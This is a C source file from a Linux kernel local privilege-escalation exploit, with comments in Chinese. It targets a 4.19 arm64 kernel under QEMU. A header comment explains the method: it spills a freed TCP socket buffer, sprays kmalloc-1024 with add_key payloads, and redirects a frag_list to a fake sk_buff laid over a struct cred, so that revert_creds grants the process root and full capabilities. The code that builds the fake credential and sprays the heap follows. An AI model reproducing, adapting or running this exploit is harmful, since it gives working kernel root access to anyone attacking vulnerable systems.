/* land_cred.c — 提权落地（路径 B：nomerge 适配）
 *
 * 背景：目标内核 CONFIG_SYSVIPC=n（msg_msg 不可用）且
 * CONFIG_SLAB_MERGE_DEFAULT=n（slab_nomerge=true，kmalloc-1024 与
 * skbuff_fclone_cache 不合并），上游 "msg_msg 重占 fclone 槽" 不适用。
 *
 * 4.19 链（本文件实现）：
 *   1. leak 阶段已把 pipe 数据页（每 pipe 第一页）预填为 fake 内容
 *      （UAR_FAKE_PAGE_OFF=0x400，QEMU nokaslr slide=0），并泄露了
 *      pipe_buffer[0].page（struct page*）。由此算线性映射地址 fake_addr。
 *   2. B（aux_rx 的悬挂 skb2）的 head 是 kmalloc-1024 对象：
 *      sk_stream_alloc_skb(size=0) → alloc_skb_fclone(0+320)
 *      → SKB_DATA_ALIGN(320)+SKB_DATA_ALIGN(shinfo=320)=640 → kmalloc-1024，
 *      end=1024-320=704 → shinfo 位于 head 对象 +704。
 *      该 head 在 leak 的 ACK 阶段随之释放回 kmalloc-1024。
 *   3. land：add_key("user", payload 1000B) = 24+1000=1024 → kmalloc-1024
 *      重占 B head；payload[680..1000) 对应对象 +704..1024 = shinfo：
 *        frag_list = fake_addr, dataref = 1, nr_frags = 0, tx_flags = 0
 *   4. close(aux_rx)：tcp_close 对 receive_queue 里悬挂 B 再走一次
 *      __kfree_skb → skb_release_head_state（sock_wfree 二次调用，WARN）
 *      → skb_release_data：cloned=1，dataref 1→0 → 释放：
 *        nr_frags=0；frag_list=fake → kfree_skb_list(fake)：
 *          skb_unref(users=1) → skb_release_head_state(fake)
 *          → destructor(fake)@+0x60 = revert_creds(fake as cred)
 *          → current->cred = fake（uid/euid=0, caps=全, security=FAKE_TSEC）
 *        → skb_release_data(fake) 跳过（head=0）
 *        → kfree_skbmem(fake)：fclone=3(CLONE) 且 fclone_ref=2→1 不释放
 *      → 回到 B：skb_free_head(B) kfree(B head 对象)。
 *
 * fake sk_buff 与 cred 重叠（4.19 实测偏移，见编译期 offsetof）：
 *   +0x00 skb->next = 0  ⇔ cred.usage=0, uid=0（revert_creds 只置指针，
 *          退出时 put_cred 对 usage=0 做 atomic_dec→-1 不触发 __put_cred）
 *   +0x28..+0x4f skb->cb ⇔ cap_inheritable/permitted/effective/bset/ambient
 *   +0x60 destructor ⇔ process_keyring = revert_creds
 *   +0x78 nf_bridge  ⇔ security = FAKE_TSEC（nf_bridge_put 仅 dec use 256→255）
 *   +0x80 user = root_user, +0x88 user_ns = init_user_ns（byte6=0xff →
 *          cloned=1,nohdr=1,fclone=3）, +0x90 group_info = init_groups
 *   +0xe0 head = 0（跳过 fake 的 skb_release_data）
 *   +0xf4 users = 1（4.19 目标内核 sizeof(sk_buff)=248，非 232）
 *   +0xf8 fclone_ref = 2（fclone=3 走 CLONE 分支：container_of(skb2)=fake-0xf8，
 *          refcount 位于 (fake-0xf8)+0x1f0 = fake+0xf8，2→1 不归零不释放）
 */
#include "uar.h"
#include "zyb419_syms.h"

#ifdef SYS_add_key
/* ok */
#else
#define SYS_add_key 217
#endif
#ifndef SYS_keyctl
#define SYS_keyctl 218
#endif
#define KEYCTL_JOIN_SESSION_KEYRING 1
#define KEY_SPEC_SESSION_KEYRING    (-3)

/* 4.19 arm64 VA_BITS=39 布局（arch/arm64/include/asm/memory.h/pgtable.h）
 *   PAGE_OFFSET    = 0xffffffc000000000
 *   VMEMMAP_SIZE   = 1 << (39 - 12 - 1 + 6) = 1<<32
 *   VMEMMAP_START  = PAGE_OFFSET - VMEMMAP_SIZE = 0xffffffbf00000000
 *   vmemmap(ptr)   = VMEMMAP_START - (memstart_addr >> PAGE_SHIFT)
 *   __pfn_to_page  = vmemmap + pfn
 * ⇒ page - VMEMMAP_START = (pfn - memstart_pfn) * 64
 * ⇒ phys  = memstart + (page-VMEMMAP_START)/64*4096
 * ⇒ linear= PAGE_OFFSET + (page-VMEMMAP_START)/64*4096（memstart 消掉） */
#define QEMU_PAGE_OFFSET     0xffffffc000000000UL
#define QEMU_VMEMMAP_START   0xffffffbf00000000UL
#define STRUCT_PAGE_SIZE     64UL                 /* sizeof(struct page) */

#define KEY_PAYLOAD_LEN      1000U  /* 24 + 1000 = 1024 → kmalloc-1024 */
#define KEY_SHINFO_OFF       680U   /* 对象 +704（shinfo） - payload +24 */
#define KEY_MAX_KEYS         24U

static void put_u32(unsigned char *p, unsigned off, uint32_t v)
{
    memcpy(p + off, &v, 4);
}

static void put_u64(unsigned char *p, unsigned off, uint64_t v)
{
    memcpy(p + off, &v, 8);
}

void uar_build_fake_cred(unsigned char *f, uint64_t slide)
{
    const uint64_t all_caps = 0x3fffffffffULL;
    uint64_t revert_creds = uar_sym(UAR_SYM_REVERT_CREDS, slide);
    uint64_t root_user    = uar_sym(UAR_SYM_ROOT_USER, slide);
    uint64_t init_user_ns = uar_sym(UAR_SYM_INIT_USER_NS, slide);
    uint64_t init_groups  = uar_sym(UAR_SYM_INIT_GROUPS, slide);
    uint64_t fake_tsec    = uar_sym(UAR_SYM_FAKE_TSEC, slide);

    memset(f, 0, 256);
    if (!revert_creds || !root_user || !init_user_ns || !init_groups ||
        !fake_tsec)
        return;

    put_u64(f, 0x28, all_caps);        /* cap_inheritable */
    put_u64(f, 0x30, all_caps);        /* cap_permitted */
    put_u64(f, 0x38, all_caps);        /* cap_effective */
    put_u64(f, 0x40, all_caps);        /* cap_bset */
    put_u64(f, 0x48, all_caps);        /* cap_ambient */
    put_u64(f, 0x60, revert_creds);    /* skb->destructor / process_keyring */
    put_u64(f, 0x78, fake_tsec);       /* skb->nf_bridge / cred.security */
    put_u64(f, 0x80, root_user);       /* skb len/data_len / cred.user */
    put_u64(f, 0x88, init_user_ns);    /* cred.user_ns（byte6=0xff→fclone=3） */
    put_u64(f, 0x90, init_groups);     /* cred.group_info */
    put_u32(f, 0xf4, 1U);              /* skb.users = 1 */
    put_u32(f, 0xf8, 2U);              /* skb2 的 fclone_ref（2→1 不释放） */
}

int uar_land_cred(void)
{
    unsigned char payload[KEY_PAYLOAD_LEN];
    uint64_t page, off, pfn_rel, phys, linear, fake_addr;
    unsigned made = 0;
    int last_err = 0;

    UAR_LOG("land 路径 B（nomerge）：key 重占 B head → shinfo.frag_list → fake cred");
    if (g_state.stage < 2 || !g_leak_pipes_alive || !g_leak_pipe_page) {
        UAR_LOG("前置未就绪（stage=%d pipes=%d page=%#llx）", g_state.stage,
                g_leak_pipes_alive, (unsigned long long)g_leak_pipe_page);
        return -1;
    }

    /* struct page* → 线性映射地址（arm64 vmemmap 偏移已抵消 memstart） */
    page = g_leak_pipe_page;
    if ((page >> 48) != 0xffff || page < QEMU_VMEMMAP_START ||
        page >= QEMU_VMEMMAP_START + 0x100000000UL) {
        UAR_LOG("page 指针不在 vmemmap 区: %#llx", (unsigned long long)page);
        return -1;
    }
    off = page - QEMU_VMEMMAP_START;
    if (off % STRUCT_PAGE_SIZE != 0) {
        UAR_LOG("page 指针未按 64B 对齐: %#llx", (unsigned long long)page);
        return -1;
    }
    pfn_rel = off / STRUCT_PAGE_SIZE;
    phys = 0x40000000UL + (pfn_rel << 12); /* QEMU virt memstart=0x40000000 */
    linear = QEMU_PAGE_OFFSET + (pfn_rel << 12);
    fake_addr = linear + UAR_FAKE_PAGE_OFF;
    UAR_LOG("pipe page=%#llx delta_pfn=%#llx phys=%#llx linear=%#llx fake=%#llx",
            (unsigned long long)page, (unsigned long long)pfn_rel,
            (unsigned long long)phys, (unsigned long long)linear,
            (unsigned long long)fake_addr);

    /* session keyring 用于挂 add_key */
    if (syscall(SYS_keyctl, KEYCTL_JOIN_SESSION_KEYRING, "uar419") < 0)
        UAR_LOG("JOIN_SESSION_KEYRING: %s（继续）", strerror(errno));

    /* shinfo @ payload+680 = 对象+704：frag_list=fake_addr, dataref=1 */
    memset(payload, 0, sizeof(payload));
    put_u64(payload, KEY_SHINFO_OFF + 8, fake_addr);  /* frag_list */
    put_u32(payload, KEY_SHINFO_OFF + 32, 1U);        /* dataref */

    /* key spray：24+1000=1024 → kmalloc-1024，轮询 4 个 CPU 覆盖 freelist */
    for (unsigned i = 0; i < KEY_MAX_KEYS; i++) {
        char desc[16];
        long k;
        snprintf(desc, sizeof(desc), "u%02u", i);
        uar_pin_cpu((int)(i % 4));
        k = syscall(SYS_add_key, "user", desc, payload,
                    (size_t)KEY_PAYLOAD_LEN, KEY_SPEC_SESSION_KEYRING);
        if (k < 0) {
            last_err = errno;
            break;
        }
        made++;
    }
    UAR_LOG("key spray: %u keys (1000B payload → kmalloc-1024, shinfo@%u) err=%d",
            made, KEY_SHINFO_OFF, last_err);
    if (!made)
        return -1;

    /* 触发：close(aux_rx) → tcp_close purge receive_queue → __kfree_skb(B)
     * → skb_release_data → kfree_skb_list(frag_list=fake) → revert_creds(fake) */
    uar_pin_cpu(g_race_q_cpu);
    if (g_aux_rx >= 0) {
        close(g_aux_rx);
        g_aux_rx = -1;
    }
    UAR_LOG("aux_rx closed（已触发 B 二次释放 → fake cred）");

    if (getuid() == 0 && geteuid() == 0) {
        g_state.stage = 3;
        UAR_LOG("ROOT 达成 uid=0 euid=0（current->cred=fake，caps 全开）");
        return 0;
    }
    UAR_LOG("路径 B 未命中（uid=%d euid=%d）", getuid(), geteuid());
    return -1;
}
